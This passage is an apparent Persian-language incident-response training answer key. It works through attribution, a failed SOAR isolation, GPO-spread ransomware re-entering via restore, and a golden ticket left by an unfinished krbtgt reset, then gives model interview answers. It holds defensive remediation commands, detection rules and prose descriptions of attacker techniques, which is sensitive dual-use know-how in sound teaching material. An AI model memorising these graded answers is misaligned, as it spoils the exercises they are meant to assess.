«CA-2027-04 اصلاح می‌شود. بررسی 4 از 10 کامپیوتر را پوشش داد. یک ایستگاه کاری که در زمان بررسی خاموش بود، از 12 نوامبر آلوده بوده و امروز شناسایی و ایزوله شد. 5 سرور ابزار امنیتی کلاینت Velociraptor ندارند و جداگانه بررسی می‌شوند. گزارش تکمیلی تا [تاریخ].»
6. روش برای hunt‌های بعدی : گزارش compromise assessment همیشه جدول پوشش دارد. یک hunt تا وقتی همه‌ی host‌های in-scope یا flow دارند یا صریحاً «پوشش‌داده‌نشده» علامت خورده‌اند، بسته نمی‌شود. hunt زنده (وضعیت فعلی) را با retro-hunt در SIEM (گذشته) ترکیب کن.

جدول پوشش درست CA-2027-04 :

| host | ‏client ‏Velociraptor | ‏hunt flow | ‏Wazuh | پوشش |
|---|---|---|---|---|
| DC01 | دارد | ‏FINISHED | دارد | کامل |
| WS01 | دارد (تازه) | ‏FINISHED | دارد | کامل |
| WS02 | دارد، خاموش در کل بازه | ندارد | دارد | فقط SIEM، که بررسی نشد |
| SRV-LNX01 | دارد | ‏FINISHED | دارد | کامل |
| ANL01 | دارد | ‏FINISHED | دارد | کامل |
| EX01 | ندارد | – | دارد | فقط SIEM |
| VR01 | ندارد | – | دارد | فقط SIEM |
| MISP01 | ندارد | – | دارد | فقط SIEM |
| HIVE01 | ندارد | – | دارد | فقط SIEM |
| SHUF01 | ندارد | – | دارد | فقط SIEM |

**detection**

اصلاح در روش است. `L3-10-hunt-coverage.vql` فهرست client‌ها را با flow های یک hunt مقایسه می‌کند و هر client بدون flow را با last_seen نشان می‌دهد. خروجی آن را با فهرست کامپیوترهای AD مقایسه کن.
یک alert قدیمی که اشتباه بسته شده هم سیگنال است : برای CA، همیشه تاریخچه‌ی alert‌های مرتبط (اینجا 101726، 103630، 103631) را روی کل دوره‌ی retention مرور کن.

**درس**

موقعیت : یک hunt با «همه تمام شد، صفر یافته».
‏junior : صورت کسر را گزارش می‌کند.
‏senior : اول مخرج را می‌سازد : چه چیزی باید دیده می‌شد، و چه چیزی دیده نشد.
درس : گزارش منفی بدون جدول پوشش، یک ادعای بدون مخرج است.

---

### پاسخ T-2309

**قدم‌های بررسی**

1. ادعا را از پایه‌اش جدا کن. «HIGH confidence» یک برچسب است. وزن آن به B1 تا B5 بستگی دارد، نه به نام VendorY.
2. ‏B1، IP مشترک : ‏E2 نشان می‌دهد 203.0.113.77 یک VPS اشتراکی با صورت‌حساب ساعتی است و در سه سال 214 دامنه داشته، از جمله kit های فیشینگ سه cluster دیگر. استفاده‌ی مشترک از یک IP با دو سال فاصله روی hosting ارزان تقریباً هیچ وزنی ندارد.
3. ‏B2، chisel : ابزار متن‌باز و عمومی است. هر کسی می‌تواند از آن استفاده کند. وزن تقریباً صفر.
4. ‏B3، روال رشته : ‏E3 نشان می‌دهد همین 23 خط در یک repo عمومی با بیش از 140 کپی هست. احتمالاً هم VX-217 و هم «SANDPIPE» آن را از همان‌جا برداشته‌اند. وزن صفر، و حتی هشدار درباره‌ی دقت VendorY.
5. ‏B4، ساعت کاری : داده‌ی خود ما (E4) 06:10 تا 14:40 UTC است، با 1 تا 1.5 ساعت اختلاف با ادعای VendorY. با چند منطقه‌ی زمانی و هفته‌ی کاری یکشنبه تا پنجشنبه جور است و جعلش آسان است. وزن پایین.
6. ‏B5، منبع نامشخص : قابل ارزیابی نیست. در تحلیل ما وزن ندارد.
7. ‏E5، خبر : فقط از VendorY نقل می‌کند. این circular reporting است، نه تأیید مستقل.
8. ‏Diamond model : adversary نامعلوم. capability : ابزارهای عمومی، به‌علاوه‌ی DeviceSync که تنها جزء متمایز است. infrastructure : ‏VPS اشتراکی. victim : شرکت‌های کوچک و متوسط، با طعمه‌های مالی (H2_Bonus_Statement، `payroll-portal.example`).
9. ‏ACH با چهار فرض : H1 گروه دولتی Sandglass، H2 گروه مجرم مالی، H3 بازیگر دیگری که از همین ابزارهای عمومی استفاده می‌کند، H4 خطای VendorY در ادغام دو cluster. B1 تا B4 با هر چهار فرض سازگارند، پس diagnostic نیستند. طعمه‌های مالی و هدف credential کمی به H2 وزن می‌دهد.
10. ‏E7 را بخوان : یک ادعای «دولتی» در ارتباط با بیمه می‌تواند به استناد بند 4.2 پوشش را از بین ببرد. این دیگر سؤال فنی نیست. سؤال حقوقی است.

**verdict**

ادعای «APT-Sandglass، اطمینان بالا» : پشتیبانی‌نشده.
داوری ما : J2 سر جایش می‌ماند. پشت DeviceSync 2.3 احتمالاً VX-217 است، با اطمینان متوسط. پیوند VX-217 با APT-Sandglass یا هر دولتی : اطمینان پایین، بدون شاهد diagnostic.
‏BLUF برای CEO :
«حمله کار گروهی است که ما آن را VX-217 می‌نامیم. شواهد کافی برای نسبت دادن آن به یک دولت یا گروه مشخص نیست، و این اقدامات دفاعی ما را تغییر نمی‌دهد. پیش از هر صحبت با بیمه درباره‌ی هویت مهاجم، با مشاور حقوقی هماهنگ کنید.»

**چه چیزی دروغ گفت**

برچسب «HIGH confidence» در SR-2027-31، و خبری که آن را تکرار کرد. یک منبع دو بار شنیده شد و دو منبع به نظر آمد.

**علت**

پیش‌نویس INT-2027-022 اطمینان یک فروشنده را بدون ارزیابی منبع و بدون ACH کپی کرد.
‏ATT&CK فقط برای نشان دادن این‌که چرا این شواهد هویت را ثابت نمی‌کنند : T1588.002 (ابزار آماده مثل chisel) و T1583.003 ‏(VPS) دقیقاً همان رفتارهایی‌اند که بازیگران زیادی به اشتراک دارند.

‏**containment و remediation**

1. ‏INT-2027-022 را برگردان. BLUF بالا، بخش «شواهد و وزن هر کدام»، و «چه چیزی داوری را عوض می‌کند».
2. توصیه‌ی (1) : رد. هیچ ادعای «دولتی» به بیمه نمی‌رود. فقط واقعیت‌ها، و از راه مشاور حقوقی. ادعای غیرمستند می‌تواند به پوشش آسیب بزند.
3. توصیه‌ی (2) : خرید feed بر اساس PIR و ارزیابی کیفیت، نه بر اساس یک گزارش. این گزارش خودش شاهد ضعف دقت آن فروشنده است.
4. توصیه‌ی (3) : رد. 214 دامنه‌ی تاریخی یک IP اشتراکی indicator نیستند، نتیجه‌ی pivot‌اند. فقط IOC های فعلی VX-217 را با تاریخ انقضا block کن. IP اشتراکی را با دقت و با انقضا.
5. ‏VendorY را در MISP با Admiralty مناسب برای این گزارش ثبت کن (منبع با سابقه، ولی این ادعا : «doubtful»).
6. جواب سؤال 5 : ‏attribution تقریباً هیچ کنترل فنی را عوض نمی‌کند. detection بر اساس TTP، containment و hardening همان است. چیزهایی که ممکن است عوض شود : گزارش به مراجع قانونی، ارتباط با بیمه، و انتظار ما از ماندگاری و هدف‌گیری دوباره (J4).

**detection**

این ticket rule ندارد. کنترل در فرایند intel است :
هر ادعای attribution در یک brief باید ACH پیوست داشته باشد.
هر منبع با Admiralty ارزیابی شود. اطمینان ما هیچ‌وقت از اطمینان منبع کپی نمی‌شود.
تکرار یک ادعا در رسانه، منبع مستقل حساب نمی‌شود، مگر شاهد تازه بیاورد.

**درس**

موقعیت : یک گزارش معتبر با «اطمینان بالا» و مدیری که یک جمله می‌خواهد.
‏junior : اطمینان فروشنده را کپی می‌کند، چون نام بزرگ است و خبر هم تأییدش کرده.
‏senior : هر پایه را جدا وزن می‌کند، پایه‌های غیر diagnostic را کنار می‌گذارد، و پیامد حقوقی یک کلمه را می‌بیند.
درس : ‏attribution ادعایی است که کمترین سود دفاعی و بیشترین هزینه‌ی اشتباه را دارد.

---

### پاسخ T-2310

**قدم‌های بررسی**

1. دو موضوع را جدا کن : alert ‏103620 روی EX01، و isolation ای که mail را قطع کرد.
2. ‏103620 : ‏`procdump64.exe` در Downloads ‏t0.n.amini، در روزی که CHG-2027-090 اجازه‌ی dump ‏Exchange را برای پشتیبانی Microsoft داده. feed ‏CIRCL این hash را با برچسب `tool:procdump` دارد : ابزار دوکاربردی، نه بدافزار. با t0.n.amini تأیید کن.
3. حالا زنجیره‌ی تصمیم SOAR را از لاگ‌ها بساز (E4) : دیسک SHUF01 در 22:40 پر شد. export ساعت 23:00 نتوانست CSV را بنویسد. glue در 23:00:04 «0 rows» را load کرد. در 23:07:09 EX01 را «normal» دید و درخواست containment ساخت. User Input ساعت 23:22:09 بعد از 900 ثانیه به‌جای deny، continue شد.
4. لایه‌های guardrail ‏L3-07 را یکی‌یکی بشمار و ببین کدام change آن را برداشت :

| لایه در L3-07 | وضعیت امشب | ‏change |
|---|---|---|
| ‏regex ‏Shuffle ‏`^WS\d{2}$` | ‏EX01 را می‌پذیرد | ‏CHG-2027-085 |
| ‏protected_hosts در glue | جای خود را به lookup داد. CSV خالی، پیش‌فرض «normal» | ‏CHG-2027-088 |
| تأیید انسانی، timeout یعنی deny | ‏timeout یعنی continue | ‏CHG-2027-088 |
| ‏RBAC ‏soar-ar فقط agent های WS | ‏`agent:id:*` | ‏CHG-2027-081 |
| اسکریپت فقط روی WS01 و WS02 | روی همه‌ی agent های Windows | ‏CHG-2027-085 |
| ‏guard روی endpoint | فقط «نام host برابر نام agent» | ‏CHG-2027-085 |

5. هر change جدا «موقت» و منطقی بود. با هم، شش لایه‌ی مستقل را به صفر رساندند.
6. ‏E5 تأیید می‌کند isolation همان L1-07 است : پروفایل‌ها Block، سه rule مجاز برای Wazuh و DC، و `state.json` موجود. agent وصل است (E1)، ولی آزادسازی در طراحی L3-07 دستی است.

**verdict**

‏103620 : benign true positive. ابزار دوکاربردی در یک change تأییدشده.
‏isolation ‏EX01 : رخداد عملیاتی P1 که خود ما ساختیم. نه حمله، ولی قطع سرویس حیاتی برای 8 ساعت.
اطمینان : بالا. لاگ‌های SHUF01 و glue زنجیره را کامل نشان می‌دهند.

**چه چیزی دروغ گفت**

‏`criticality=normal`. ‏glue نبودِ داده را با «عادی بودن» یکی گرفت. یک فایل خالی، همه‌ی سرورها را قابل isolate کرد.

**علت**

‏guardrail‌ها fail-open طراحی شدند : پیش‌فرض lookup «normal» بود و پیش‌فرض timeout «continue».
‏defense in depth فقط وقتی کار می‌کند که لایه‌ها مستقل باشند. سه change «موقت» بدون تاریخ انقضا و بدون بازبینی مشترک، همه‌ی لایه‌ها را به یک نقطه‌ی شکست (CSV روی یک دیسک) وصل کردند.
ریشه‌ی فنی فوری : دیسک SHUF01 پر شد، همان سناریوی Q19 در L3-07.
‏ATT&CK : هیچ. این خطای خود ما است.

‏**containment و remediation**

ترتیب برگرداندن EX01 :
1. ‏night auto-approve را همین الان خاموش کن تا isolation دیگری رخ ندهد (timeout برگردد به deny).
2. از کنسول Hyper-V روی EX01، قبل از آزادسازی : کپی `state.json`، export فایروال که اسکریپت L1-07 ساخته، و event‌های 200 و 300. ‏dump ‏Exchange که t0.n.amini گرفته داده‌ی حساس (mail و احتمالاً credential) دارد. جایش را ثبت کن و طبق CHG-2027-090 مدیریتش کن.
3. ‏elevated روی EX01 : `& 'C:\Program Files (x86)\ossec-agent\active-response\bin\L1-07-Set-HostIsolation.ps1' -Disable`. انتظار : event ‏201 و rule ‏103736.
4. تأیید : `Get-NetFirewallProfile` با پیش‌فرض‌های قبلی، mail flow با `Test-ServiceHealth` و یک ایمیل آزمایشی، Outlook از یک کلاینت.
5. ‏case ‏TheHive را با verdict ‏BTP برای 103620 ببند. یک PIR جدا برای قطعی باز کن.

اصلاح‌ها :
1. ‏CHG-2027-088 را برگردان. timeout یعنی deny. اگر شب on-call نیست، شب isolation خودکار نیست.
2. ‏lookup دارایی fail-closed : اگر CSV کمتر از حداقل ردیف (مثلاً 10) دارد، یا بیشتر از 26 ساعت عمر دارد، یا قابل خواندن نیست، هیچ containment ای انجام نشود و alert بیاید.
3. ‏protected_hosts ثابت در glue را برگردان، مستقل از CMDB. دو لایه، نه یکی.
4. ‏CHG-2027-085 را برگردان : اسکریپت فقط روی WS01 و WS02، و guard روی endpoint با یک allowlist محلی. regex ‏Shuffle دوباره `^WS\d{2}$`. isolation سرورها یک workflow جدا با تأیید دو نفره.
5. ‏CHG-2027-081 را درست کن : RBAC فقط برای agent های 013 و 014.
6. سلامت SHUF01 : پایش دیسک در L3-08، و پاک‌سازی log های docker.
7. هر change «موقت» تاریخ انقضا و صاحب داشته باشد.
8. ‏feed : hash ابزارهای دوکاربردی را در MISP با `to_ids` خاموش یا به‌شکل warninglist نگه دار تا به‌جای 103620، rule ضعیف 103621 صدا دهد.

**detection**

‏104050 : ‏103730 که پیامش «approved via auto-night-timeout» دارد، level 12. هر تأیید خودکار باید یک نفر را خبر کند.
‏104051 : ‏event ‏200 ‏L107Isolation روی هر host که نامش با `WS\d{2}` شروع نمی‌شود، level 15. یک canary روی خود طراحی.
پیشنهاد برای L3-07 : glue تعداد ردیف‌های load‌شده را در هر اجرا log کند و Wazuh روی «0 rows» صدا دهد. (در افزوده‌ها.)

**درس**

موقعیت : یک اتوماسیون که کار درستی برای یک alert انجام داد، ولی روی host اشتباه.
‏junior : می‌پرسد «چرا alert آمد؟».
‏senior : می‌پرسد «چرا هیچ کدام از guardrail‌ها نگهش نداشت؟» و هر پیش‌فرض را fail-closed می‌کند.
درس : یک اتوماسیون پاسخ باید وقتی داده ندارد، کاری نکند. «نمی‌دانم» هیچ‌وقت نباید به «ادامه بده» ترجمه شود.

---

### پاسخ T-2311

**قدم‌های بررسی**

1. ‏timeline را از E1 بساز. اولین نشانه 2027-11-30 02:40 است : IFM با svc_scan. یعنی پایگاه داده‌ی AD از آن روز در دست مهاجم است.
2. ‏12-01 : ساخت GPO در 03:12، link روی ریشه‌ی domain در 03:14، `dtel.exe` در NETLOGON در 03:15.
3. ‏12-01 03:41 تا 05:22 : ‏`dtel.exe` روی 96 host با `-t 2027-12-04T21:10:00Z` اجرا شد. ابزار تا زمان تعیین‌شده صبر کرد. دو host که در این فاصله restart شدند رمز نشدند.
4. ‏12-04 21:10 : رمزگذاری.
5. حالا restore را کنار timeline بگذار : backup ‏2027-12-04 01:00 بعد از 12-01 گرفته شده. پس GPO، link، `ScheduledTasks.xml` و `dtel.exe` همه داخل آن backup هستند. restore دقیقاً همان ابزار انتشار را برگرداند. E3 همین را نشان می‌دهد : GPO و `dtel.exe` امروز هنوز هستند.
6. چرا فقط 23 PC بازسازی‌شده؟ ‏E5 : ‏D-WS031 در 17:08 بعد از join ‏restart شد. اولین پردازش GPO، immediate task را ساخت و اجرا کرد. زمان `-t` گذشته بود، پس `dtel.exe` بلافاصله رمز کرد. PC های قدیمی‌تر یا قبلاً رمز شده بودند یا task را قبلاً گرفته بودند. این‌که GPP یک immediate task را روی host ای که قبلاً اجرایش کرده دوباره اجرا می‌کند یا نه، به تنظیمات task بستگی دارد (جزئیات نامطمئن).
7. ‏AV «clean» : یک XML در SYSVOL و یک exe که signature ندارد. AV به سؤال «فایل شناخته‌شده‌ی بد هست؟» جواب داد.
8. ‏svc_scan (E6) : عضو Domain Admins، رمز از 2025، فروشنده از 2026 رفته، و هنوز فعال. این حساب هنوز در دست مهاجم است.
9. هشدارها : ‏103330، 103920، 103921، 103922 و 96 بار 103923 همه آمدند و همه با «Defender telemetry, vendor rollout» بسته شدند. هیچ change ای پشتشان نبود. یکشنبه 17:12 به بعد هم 103923 روی 23 host تازه آمد و کسی نگاه نکرد.

**verdict**

‏True positive، ‏P1. باج‌افزار با انتشار از راه GPO، و ورود دوباره‌ی آن با restore.
اطمینان : بالا برای مکانیزم ورود دوباره. پایین برای نقطه‌ی ورود اولیه، چون قبل از 11-30 بررسی نشده است.

**چه چیزی دروغ گفت**

دو چیز. «backup دیشب» : جدید بودن backup را با تمیز بودن آن یکی گرفتند. و «AV scan clean» : ابزار انتشار باج‌افزار یک GPO است، نه یک فایل با signature.

**علت**

‏attack chain :
حساب فروشنده‌ی قدیمی با DA : T1078.002.
‏IFM روی D-DC01 : T1003.003.
ساخت و link یک GPO : T1484.001.
‏immediate scheduled task از راه GPP : T1053.005.
گذاشتن `dtel.exe` در NETLOGON برای اجرا روی همه : T1570.
رمزگذاری : T1486.
ریشه‌ی فرایندی : انتخاب نقطه‌ی restore قبل از تعیین شروع compromise، و یک حساب سرویس بی‌صاحب با DA.

‏**containment و remediation**

ترتیب :
1. حفظ evidence، چند دقیقه : `Backup-GPO -Guid 9a2f6c11-4e7b-4d21-8c3a-71f05b2e9d40 -Path <case folder>`، کپی `ScheduledTasks.xml`، کپی و hash ‏`dtel.exe`. نمونه را فقط به‌شکل 7z رمزدار و فقط به MAL-NET ببر. همه‌ی این‌ها داده‌ی محرمانه‌ی مشتری است و بیرون از scope قرارداد نمی‌رود.
2. توقف انتشار : link GPO را از ریشه‌ی domain بردار و GPO را «All settings disabled» کن. `dtel.exe` را از NETLOGON حذف کن. روی D-DC02 تأیید کن که DFSR تغییر را replicate کرده.
3. ‏svc_scan را غیرفعال کن. همه‌ی حساب‌ها و گروه‌هایی که از 11-30 ساخته یا تغییر کرده‌اند را پیدا کن.
4. ‏23 PC را از شبکه جدا نگه دار تا GPO برداشته شود. بعد reimage، با شبکه‌ی جدا تا join.
5. ‏Tier 0 recovery به سبک L3-09 : فرض کن همه‌ی hash ها از 11-30 دزدیده شده‌اند. reset دوگانه‌ی krbtgt با تأیید replication بین دو reset (T-2312 دقیقاً همین را نشان می‌دهد)، reset همه‌ی حساب‌های privileged و سرویس، بعد همه‌ی کاربران.
6. ‏hunt برای persistence دیگر : `Get-GPO -All` با ModificationTime بعد از 2027-11-01، task و service جدید روی DC‌ها، تغییر AdminSDHolder، حساب‌های جدید، اسکریپت‌های تازه در SYSVOL.

کارهایی که فعلاً نباید بکنی :
دوباره DC را از backup دیگری restore نکن. هر backup بعد از 11-30 آلوده است و backup های قبل از آن هم ممکن است ورود اولیه را داشته باشند.
‏GPO و `dtel.exe` را قبل از جمع‌آوری پاک نکن.
‏PC ها را قبل از برداشتن GPO دوباره نساز.

چه چیزی باید جلوی restore را می‌گرفت :
تعیین شروع compromise قبل از انتخاب نقطه‌ی restore، و اجرای `L3-09-Test-RestoredDC.ps1 -SuspectSince '2027-11-23T00:00:00Z'` (اولین شاهد، 11-30، منهای یک هفته حاشیه) روی DC ‏restore‌شده در شبکه‌ی جدا، قبل از وصل کردن آن به شبکه. check ‏C06 همین GPO را (تغییر بعد از تاریخ مشکوک و داشتن `ScheduledTasks.xml`) و check ‏C07 همین `dtel.exe` را در NETLOGON نشان می‌داد. ADM-D این اسکریپت را نداشت، چون rule pack به مشتری رفته بود ولی playbook نه. «restore بعد از پاک‌سازی شناخته‌شده»، یا «restore از قبل از compromise به‌علاوه‌ی پاک‌سازی».

**detection**

هشدارها بودند. شکست در triage بود : هر GPO تازه یا link روی ریشه‌ی domain بدون change، یک تماس تلفنی می‌خواهد، نه یک بستن.
‏104060 : ‏Sysmon 11 روی DC برای `ScheduledTasks.xml` در `\Policies\{GUID}\Machine\Preferences\ScheduledTasks\`، level 12.
‏104061 : ‏10 بار 103923 در 600 ثانیه روی هر host، level 15 : اجرای domain-wide از NETLOGON.
بهداشت حساب : هر حساب سرویس در DA یک صاحب و تاریخ بازبینی دارد. حسابی که صاحبش رفته، غیرفعال می‌شود.

**درس**

موقعیت : باج‌افزار بعد از restore برمی‌گردد.
‏junior : تازه‌ترین backup را برمی‌گرداند چون «کمترین از دست رفتن داده» را دارد.
‏senior : اول می‌پرسد compromise کی شروع شد و مکانیزم انتشار کجا زندگی می‌کند، بعد نقطه‌ی restore را انتخاب می‌کند.
درس : یک backup فقط به اندازه‌ی لحظه‌ای که گرفته شده تمیز است، نه به اندازه‌ی تازه بودنش.

---

### پاسخ T-2312

**قدم‌های بررسی**

1. ادعای ADM-D یک فرض دارد : «reset دوگانه انجام شد». اول همین را بسنج.
2. ‏E1 : ‏Reset1 در 2027-12-07 15:02:18، با KVNO از 2 به 3. ‏`Reset2` هنوز `null` است.
3. ‏E2 : اپراتور شب کار درستی کرد : قبل از Reset2 ‏`-Phase Check` زد، خطای replication به D-DC02 را دید (1722، همان rule فایروال IR) و Reset2 را عقب انداخت. مشکل ساعت 09:00 حل شد، ولی شیفت روز Reset2 را نزد و change را با اسکرین‌شات Reset1 بست. تصمیم «عقب بینداز» به شیفت بعد منتقل نشد.
4. ‏E3 تأیید مستقل : ‏`msDS-KeyVersionNumber` برابر 3 و metadata ‏`unicodePwd` با version 2، یعنی یک تغییر رمز. ‏PasswordLastSet همان زمان Reset1 است.
5. چرا Reset1 تنها کافی نیست : krbtgt دو key را نگه می‌دارد، فعلی و قبلی. KDC ticket‌هایی را که با key قبلی رمز شده‌اند هم قبول می‌کند، تا TGT‌های موجود بعد از یک reset از کار نیفتند. key قبلی همان key قبل از حادثه است، که با IFM در 11-30 دزدیده شده. فقط reset دوم آن را از تاریخچه بیرون می‌اندازد.
6. حالا ticket را بسنج (E4 تا E7) :
‏4769 با Status 0x0 روی D-DC02 برای adm.h.rostami، بدون هیچ 4768 ای از 2027-12-23. یعنی TGT از AS-REQ این DC‌ها نیامده.
‏klist : TGT با RC4، شروع امروز 06:58، پایان و renew در 2038. سیاست عادی domain عمر 10 ساعت و renew 7 روز است.
‏TGT برای adm.h.rostami، داخل session ‏l.farahani روی D-WS077.
‏4624 روی D-FS01 با `TargetDomainName` به‌شکل FQDN با حروف کوچک، در حالی که logon عادی `CLIENTD` دارد.
7. همه‌ی این‌ها با یک TGT جعلی جور است. KDC آن را قبول کرد، پس با یکی از دو key فعلی krbtgt امضا شده. با timeline، محتمل‌ترین key همان key دزدیده‌شده‌ی قبلی است.
8. برای اثبات مستقیم : در PCAP درخواست TGS از D-WS077، فیلد kvno بخش رمزشده‌ی TGT پیدا است. kvno ‏2 یعنی key قبل از Reset1. این را با PCAP ‏Security Onion مشتری، اگر هست، یا در capture بعدی چک کن.
9. ‏scope : ‏l.farahani در 06:55 با RDP از D-WS012 وارد D-WS077 شد و در 06:57 یک rundll32 با integrity بالا اجرا کرد. هم حساب l.farahani و هم D-WS012 در scope اند.

**verdict**

‏True positive، ‏P1. golden ticket با key قدیمی krbtgt، چون reset دوم هیچ‌وقت انجام نشد.
‏ADM-D اشتباه می‌کند. reset «انجام‌شده» در واقع نیمه‌کاره بود.
اطمینان : بالا برای forged بودن ticket (چهار نشانه‌ی مستقل). متوسط تا بالا برای key قدیمی، تا وقتی kvno در PCAP دیده شود.

**چه چیزی دروغ گفت**

‏change ‏CHG-D-2027-118 با وضعیت CLOSED. state file اسکریپت راست می‌گفت. هیچ‌کس آن را نخواند.

**علت**

‏attack chain :
‏key ‏krbtgt از IFM در 11-30 (T-2311) : T1003.003.
ساخت TGT جعلی : T1558.001.
تزریق ticket در session ‏l.farahani و استفاده از آن : T1550.003.
دسترسی به D-FS01 با SMB : T1021.002.
‏RDP از D-WS012 به D-WS077 : T1021.001.
ریشه‌ی فرایندی : بستن change بر اساس اسکرین‌شات مرحله‌ی اول، نه وضعیت نهایی. نبود یک check روزانه برای وضعیت reset.

‏**containment و remediation**

ترتیب امروز، همه با اجازه‌ی کتبی آقای کاظمی :
1. ‏D-WS077 و D-WS012 را از راه D-VR1 قرنطینه کن. memory ‏D-WS077 را قبل از هر چیز بگیر : ticket در حافظه‌ی session است.
2. ‏l.farahani را غیرفعال کن، session‌هایش را ببند، رمز را reset کن.
3. قبل از Reset2، چهار چک :
‏replication سالم : `repadmin /replsummary` و `repadmin /showrepl` روی هر دو DC، بدون خطا.
هر دو DC همان KVNO ‏3 را نشان دهند (`Get-ADUser krbtgt -Properties msDS-KeyVersionNumber -Server` برای هر DC). اسکریپت `L3-10-Test-KrbtgtResetState.ps1` همین را یک‌جا نشان می‌دهد.
هیچ DCSync ای بعد از Reset1 نبوده : 4662 با GUID های replication از حسابی که DC نیست، از 2027-12-07 تا امروز.
حساب‌های privileged مشکوک غیرفعال شده‌اند، تا مهاجم key تازه را دوباره نگیرد.
4. ‏Reset2 با همان اسکریپت، روی D-DC01 (PDC) : `.\L3-09-Invoke-KrbtgtReset.ps1 -Phase Reset2 -Incident INC-2027-904 -AllowMultiDc`. شرط فاصله‌ی 10.5 ساعت از Reset1 مدت‌هاست برقرار است. اسکریپت KVNO را روی هر DC چاپ می‌کند. هر دو باید 4 نشان دهند، و اگر D-DC02 هنوز 3 است، صبر کن تا replicate شود.
5. اثر روی کاربران : تقریباً هیچ. TGT‌های بعد از 12-07 با key ‏Reset1 امضا شده‌اند، و بعد از Reset2 همان key «قبلی» می‌شود و معتبر می‌ماند. فقط ticket‌های امضاشده با key قبل از حادثه از کار می‌افتند، یعنی همان ticket جعلی.
6. اگر DCSync بعد از Reset1 پیدا شد، یا معلوم نیست : بعد از Reset2، بیشتر از عمر ticket صبر کن و یک reset سوم بزن تا key ‏Reset1 هم بیرون برود.
7. بعد از Reset2 : خطاهای Kerberos با کد 0x1F ‏(rule ‏102613 در L2-06) از هر host نشان می‌دهد چه کسی هنوز ticket با key قدیمی دارد.
8. ‏CHG-D-2027-118 را دوباره باز کن. شرط بستن : `Reset2` غیر null در state file و KVNO دو واحد بالاتر از `KvnoBefore` ‏Reset1 روی همه‌ی DC‌ها.

‏golden ticket نشانه‌ی چیست :
مهاجم hash ‏krbtgt را داشته، پس کل پایگاه داده‌ی AD را داشته. فرض کن همه‌ی hash ها رفته است :
حساب‌های سرویس و کامپیوتر : با hash یک کامپیوتر، silver ticket برای همان سرویس ساخته می‌شود و اصلاً به DC نمی‌رسد. reset حساب‌های کامپیوتر سرورهای مهم (مثل D-FS01$) لازم است.
‏DSRM و هر trust.
‏persistence دیگر : حساب‌های تازه، AdminSDHolder، SID history، GPO (T-2311).
محافظت‌های PAC بعد از KB5008380 ticket برای حساب‌های ناموجود را رد می‌کنند، ولی ticket جعلی برای یک حساب واقعی مثل adm.h.rostami را نه.
‏disable کردن adm.h.rostami ticket جعلی را فوراً باطل نمی‌کند. رفتار KDC در بررسی دوباره‌ی حساب برای TGT های قدیمی‌تر از حدود 20 دقیقه را در lab تست کن (جزئیات نامطمئن). Reset2 راه حل قطعی است.

**detection**

‏104070 : ‏4624 نوع 3 با Kerberos و `TargetDomainName` به‌شکل FQDN، level 13. این rule یک ردپای رایج ticket‌های جعلی را می‌گیرد. همه‌ی ابزارها آن را ندارند. پس نبودنش چیزی را رد نمی‌کند.
‏104071 : ‏4769 موفق برای حسابی که در CDB list حساب‌های در مرخصی یا غیرفعال است، level 13.
‏«4769 بدون 4768 در N ساعت گذشته» در Wazuh قابل نوشتن نیست، چون rule نبودن را نمی‌بیند. این را یک analytic شبانه بکن، به سبک hunt-stack.
هر روز : `L3-10-Test-KrbtgtResetState.ps1` روی همه‌ی DC ها. اگر `Reset1` بیشتر از 24 ساعت بعد از موعد Reset2 هنوز `Reset2` ‏null دارد، یا KVNO بین DC ها فرق کند، خروجی FAIL است و کد خروج 1 می‌دهد. اجرای زمان‌بندی‌شده با Task Scheduler و ارسال نتیجه به event log، تا Wazuh آن را ببیند.

**درس**

موقعیت : تیم IT می‌گوید «کار انجام شده» و یک alert خلافش را می‌گوید.
‏junior : به change بسته‌شده اعتماد می‌کند و alert را باگ sensor می‌خواند.
‏senior : وضعیت را از منبع اصلی می‌خواند : state file، KVNO، metadata replication. «انجام‌شده» را با شاهد قبول می‌کند.
درس : یک reset ‏krbtgt تا وقتی KVNO دو بار بالا نرفته باشد، انجام نشده است.

---

## پاسخ‌نامه‌ی مصاحبه

### مصاحبه‌ی 1 : ‏baseline بعد از rebuild [L3]

**پاسخ نمونه**

اول escalation را نگه می‌دارم و سرآیند job را می‌خوانم : پنجره‌ی baseline کدام روزهاست؟
اگر baseline هفته‌ی حادثه و rebuild را در خود دارد، «تازه» یعنی «روی image تازه اولین بار دیده شد».
ردیف‌ها را با change log تطبیق می‌دهم : نصب agent‌ها، نرم‌افزار تازه، hunt های پس از حادثه.
هر ردیفی که توضیح ندارد جدا triage می‌شود.
بعد baseline را می‌خوانم. اگر فعالیت مهاجم داخل baseline است، analytic همان رفتار را دیگر «تازه» نمی‌بیند. این را جدا گزارش می‌کنم.
درباره‌ی allowlist : نه. استثنا با شرط دقیق، صاحب و تاریخ انقضا.
‏WmiPrvSE به PowerShell شکل lateral movement با WMI است. این جفت هیچ‌وقت به‌شکل جفت allowlist نمی‌شود. فقط یک command line یا اسکریپت مشخص، با انقضا.

**مصاحبه‌گر واقعاً چه می‌سنجد**

این‌که بدانی هر analytic مبتنی بر baseline یک فرض پنهان درباره‌ی «عادی بودن گذشته» دارد، و drift و poisoning را از هم جدا کنی.

**پاسخ ضعیف**

«61 مورد تازه زیاد است، P1 می‌کنیم.» یا «همه را allowlist می‌کنیم تا نویز تمام شود.»
اولی FP را به حادثه تبدیل می‌کند. دومی analytic را برای همیشه کور می‌کند.

**سؤال بعدی محتمل**

«baseline تمیز را از کجا می‌آوری وقتی retention فقط 21 روز است؟»
جواب کوتاه : از داده‌ی بعد از rebuild می‌سازم و تا 14 روز خروجی را «learning» علامت می‌زنم. یک baseline ثابت را بیرون از index نگه می‌دارم تا ISM پاکش نکند.

---

### مصاحبه‌ی 2 : ‏1102 و agent متوقف [L2]

**پاسخ نمونه**

‏reimage را نگه می‌دارم.
پاک شدن log محلی، کپی forward‌شده را پاک نمی‌کند. همه‌ی رکوردهای قبل از 1102 را در SIEM دارم.
همه‌ی channel ها پاک نشده‌اند. PowerShell، TaskScheduler و بقیه را چک می‌کنم.
بعد از پاک شدن، log محلی دوباره نوشته می‌شود. پس فعالیت بعد از قطع agent روی خود host هست.
با Velociraptor همه‌ی channel ها، task‌ها و فایل‌های تازه را جمع می‌کنم.
حساب استفاده‌شده را غیرفعال می‌کنم و reset می‌کنم. بعد reimage.
درباره‌ی سکوت 02:14 تا 06:31 : این سکوت agent است، نه سکوت مهاجم. agent متوقف بود و بعد از start، طبق تنظیم `only-future-events`، backlog را نفرستاد. log محلی همان بازه را دارد.

**مصاحبه‌گر واقعاً چه می‌سنجد**

